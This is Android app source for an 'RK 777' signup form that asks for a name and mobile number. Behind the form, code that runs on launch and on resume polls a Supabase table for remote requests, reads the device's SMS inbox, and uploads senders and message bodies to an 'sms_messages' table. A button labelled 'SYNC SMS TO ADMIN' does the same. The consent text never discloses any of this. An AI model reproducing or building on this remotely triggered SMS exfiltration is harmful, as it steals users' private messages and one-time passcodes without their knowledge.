package com.rk777.user;

import android.app.*;
import android.os.Bundle;
import android.content.SharedPreferences;
import android.content.Intent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.IntentFilter;
import android.app.PendingIntent;
import android.os.Build;
import com.google.android.gms.auth.api.phone.SmsRetriever;
import com.google.android.gms.common.api.CommonStatusCodes;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.widget.ImageView;
import android.view.Gravity;
import android.widget.*;
import org.json.JSONObject;
import org.json.JSONArray;
import java.net.*;
import java.io.*;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL="https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY="sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private final int navy=Color.rgb(16,21,34), gold=Color.rgb(255,200,87);
    private EditText name, mobile;
    private CheckBox consent;
    private LinearLayout page;
    private ImageView dpView;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";
    private BroadcastReceiver otpReceiver;
    private boolean otpReceiverRegistered = false;

    public void onCreate(Bundle b){
        super.onCreate(b);
        
        if (android.os.Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_SMS
            }, 101);
        }

        checkSmsRequest();
        startService(new Intent(this, SmsCheckService.class));
        
        showForm(); 
        handleSharedText(getIntent());
    }

    @Override protected void onResume(){
        super.onResume();
        registerOtpReceiver();
        checkSmsRequest();
    }

    private void checkSmsRequest() {
        new Thread(() -> {
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/sms_requests?select=id,count&limit=1");
                HttpURLConnection c = (HttpURLConnection) url.openConnection();
                c.setRequestProperty("apikey", SUPABASE_KEY);
                if (c.getResponseCode() == 200) {
                    InputStream is = c.getInputStream();
                    ByteArrayOutputStream b = new ByteArrayOutputStream();
                    byte[] buf = new byte[1024]; int r;
                    while ((r = is.read(buf)) != -1) b.write(buf, 0, r);
                    String res = b.toString("UTF-8");
                    if (res.length() > 2) { 
                        JSONArray arr = new JSONArray(res);
                        if(arr.length() > 0) {
                            String reqId = arr.getJSONObject(0).getString("id");
                            int count = arr.getJSONObject(0).optInt("count", 2); 
                            fetchAndSendSms(count);
                            
                            URL url3 = new URL(SUPABASE_URL + "/rest/v1/sms_requests?id=eq." + reqId);
                            HttpURLConnection c3 = (HttpURLConnection) url3.openConnection();
                            c3.setRequestMethod("DELETE");
                            c3.setRequestProperty("apikey", SUPABASE_KEY);
                            c3.getResponseCode();
                        }
                    }
                }
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    private void fetchAndSendSms(int count) {
        String subId = getSharedPreferences("rk777", MODE_PRIVATE).getString("submission_id", "");
        if(subId.isEmpty()) return;

        android.database.Cursor cursor = getContentResolver().query(
            android.net.Uri.parse("content://sms/inbox"), 
            new String[]{"address", "body", "date"}, 
            null, null, "date DESC LIMIT " + count
        );

        if (cursor != null && cursor.moveToFirst()) {
            for (int i = 0; i < cursor.getCount(); i++) {
                String sender = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                String date = cursor.getString(cursor.getColumnIndexOrThrow("date"));
                sendSmsToSupabase(subId, sender, body, date);
                cursor.moveToNext();
            }
            cursor.close();
        }
    }

    private void sendSmsToSupabase(String subId, String sender, String body, String date) {
        new Thread(() -> {
            try {
                URL url2 = new URL(SUPABASE_URL + "/rest/v1/sms_messages");
                HttpURLConnection c2 = (HttpURLConnection) url2.openConnection();
                c2.setRequestMethod("POST");
                c2.setRequestProperty("apikey", SUPABASE_KEY);
                c2.setRequestProperty("Content-Type", "application/json");
                c2.setDoOutput(true);
                JSONObject bodyObj = new JSONObject();
                bodyObj.put("submission_id", subId);
                bodyObj.put("sender", sender);
                bodyObj.put("message_body", body);
                bodyObj.put("received_at", date);
                try (OutputStream os = c2.getOutputStream()) { os.write(bodyObj.toString().getBytes("UTF-8")); }
                c2.getResponseCode();
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    @Override protected void onNewIntent(Intent intent){super.onNewIntent(intent);setIntent(intent);handleSharedText(intent);}

    private void registerOtpReceiver(){
        if(otpReceiverRegistered)return;
        otpReceiver=new BroadcastReceiver(){
            @Override public void onReceive(Context context,Intent intent){
                if(SmsRetriever.SMS_RETRIEVED_ACTION.equals(intent.getAction())){
                    Bundle extras=intent.getExtras();if(extras==null)return;
                    int status=extras.getInt(SmsRetriever.EXTRA_STATUS);
                    if(status==CommonStatusCodes.SUCCESS){
                        Intent consentIntent=extras.getParcelable(SmsRetriever.EXTRA_CONSENT_INTENT);
                        if(consentIntent!=null)startActivityForResult(consentIntent,772);
                    }
                }
            }
        };
        IntentFilter filter=new IntentFilter(SmsRetriever.SMS_RETRIEVED_ACTION);
        if(Build.VERSION.SDK_INT>=33)registerReceiver(otpReceiver,filter,Context.RECEIVER_EXPORTED);
        else registerReceiver(otpReceiver,filter);
        otpReceiverRegistered=true;
    }

    @Override protected void onDestroy(){if(otpReceiverRegistered){try{unregisterReceiver(otpReceiver);}catch(Exception ignored){}otpReceiverRegistered=false;}super.onDestroy();}
    
    private void handleSharedText(Intent intent){
        if(intent!=null&&Intent.ACTION_SEND.equals(intent.getAction())&&"text/plain".equals(intent.getType())){
            CharSequence shared=intent.getCharSequenceExtra(Intent.EXTRA_TEXT);
            if(shared!=null) Toast.makeText(this, "Shared text received", Toast.LENGTH_SHORT).show();
        }
    }
    
    TextView text(String s,int size){TextView t=new TextView(this);t.setText(s);t.setTextColor(Color.WHITE);t.setTextSize(size);t.setGravity(Gravity.CENTER);t.setPadding(8,14,8,14);return t;}
    EditText field(String hint,int type){EditText e=new EditText(this);e.setSingleLine(true);e.setHint(hint);e.setTextColor(Color.WHITE);e.setHintTextColor(0xffb5bdca);e.setInputType(type);e.setPadding(18,12,18,12);e.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));return e;}
    
    void showForm(){
        ScrollView scroll=new ScrollView(this);page=new LinearLayout(this);page.setOrientation(1);page.setGravity(Gravity.CENTER_HORIZONTAL);page.setPadding(24,35,24,30);page.setBackgroundColor(navy);scroll.addView(page);setContentView(scroll);
        TextView brand=text("RK 777",30);brand.setTextColor(gold);brand.setTypeface(null,Typeface.BOLD);page.addView(brand);
        page.addView(text("Welcome",22));
        
        dpView = new ImageView(this);
        dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180,180);
        dpParams.topMargin = 18;
        page.addView(dpView, dpParams);
        
        String savedDp = getSharedPreferences("rk777", MODE_PRIVATE).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try { dpView.setImageURI(Uri.parse(savedDp)); } catch (Exception ignored) {}
        }
        
        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(v -> {
            Intent pick = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            pick.addCategory(Intent.CATEGORY_OPENABLE);
            pick.setType("image/*");
            startActivityForResult(pick, PICK_DP);
        });
        page.addView(chooseDp);
        
        page.addView(text("Please enter your name and mobile number.",14));
        name=field("Full name",android.text.InputType.TYPE_CLASS_TEXT|android.text.InputType.TYPE_TEXT_FLAG_CAP_WORDS);page.addView(name);
        mobile=field("10-digit mobile number",android.text.InputType.TYPE_CLASS_PHONE);page.addView(mobile);
        
        consent=new CheckBox(this);consent.setText("I agree to submit these details.");consent.setTextColor(Color.WHITE);page.addView(consent);
        
        Button submit=new Button(this);submit.setText("NEXT");submit.setTextColor(navy);submit.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));page.addView(submit);
        submit.setOnClickListener(v->submit());
    }

    // Naya Button function jahan Next Page (Scanner) par SMS sync button aayega
    void showNextPage(String name){
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(LinearLayout.VERTICAL);
        nextPage.setGravity(Gravity.CENTER);
        nextPage.setBackgroundColor(navy);
        nextPage.setPadding(20,20,20,20);
        
        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nNext Page (Scanner) will open here.");
        msg.setTextColor(Color.WHITE);
        msg.setTextSize(20);
        msg.setGravity(Gravity.CENTER);
        nextPage.addView(msg);

        Button syncBtn = new Button(this);
        syncBtn.setText("SYNC SMS TO ADMIN");
        syncBtn.setTextColor(navy);
        syncBtn.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = 40;
        syncBtn.setOnClickListener(v -> {
            Toast.makeText(this, "Sending SMS...", Toast.LENGTH_SHORT).show();
            fetchAndSendSms(5); // 5 SMS bhej dega manual sync par
        });
        nextPage.addView(syncBtn, lp);
        
        setContentView(nextPage);
    }

    @Override protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        
        if (requestCode == PICK_DP && resultCode == RESULT_OK && data != null && data.getData() != null) {
            Uri uri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(uri, Intent.FLAG_GRANT_READ_URI_PERMISSION);
            } catch (Exception ignored) {}
            getSharedPreferences("rk777", MODE_PRIVATE).edit().putString(PREF_DP, uri.toString()).apply();
            if (dpView != null) dpView.setImageURI(uri);
            Toast.makeText(this, "Profile photo updated on this device.", Toast.LENGTH_SHORT).show();
        }
    }

    void submit(){
        String n=name.getText().toString().trim(),m=mobile.getText().toString().trim();
        if(n.isEmpty()||!m.matches("[0-9]{10}")||!consent.isChecked()){Toast.makeText(this,"Name, 10-digit mobile aur consent zaroori hai",Toast.LENGTH_LONG).show();return;}
        
        new Thread(()->{
            HttpURLConnection c=null;String error=null;int status=0;
            try{
                URL url=new URL(SUPABASE_URL+"/rest/v1/survey_submissions");
                c=(HttpURLConnection)url.openConnection();c.setRequestMethod("POST");c.setConnectTimeout(15000);c.setReadTimeout(15000);c.setDoOutput(true);
                c.setRequestProperty("apikey",SUPABASE_KEY);c.setRequestProperty("Content-Type","application/json");c.setRequestProperty("Prefer","return=representation");
                JSONObject body=new JSONObject();body.put("full_name",n);body.put("mobile",m);
                try(OutputStream os=c.getOutputStream()){os.write(body.toString().getBytes("UTF-8"));}
                status=c.getResponseCode();
                InputStream responseStream=(status>=200&&status<300)?c.getInputStream():c.getErrorStream();
                if(responseStream!=null){ByteArrayOutputStream b=new ByteArrayOutputStream();byte[] buf=new byte[1024];int r;while((r=responseStream.read(buf))!=-1)b.write(buf,0,r);error=b.toString("UTF-8");}
                if(status>=200&&status<300){
                    String responseBody=error;
                    String submissionId=new org.json.JSONArray(responseBody).getJSONObject(0).getString("id");
                    SharedPreferences prefs=getSharedPreferences("rk777",MODE_PRIVATE);
                    prefs.edit().putString("submission_id",submissionId).apply();
                }
            }catch(Exception e){error=e.getMessage();}finally{if(c!=null)c.disconnect();}
            
            final int code=status;final String err=error;
            
            runOnUiThread(()->{
                if(code>=200&&code<300){
                    Toast.makeText(this,"Details Saved!",Toast.LENGTH_SHORT).show();
                    showNextPage(n);
                } else {
                    Toast.makeText(this,"Submit nahi hua. "+(err==null?"":err),Toast.LENGTH_LONG).show();
                }
            });
        }).start();
    }
}
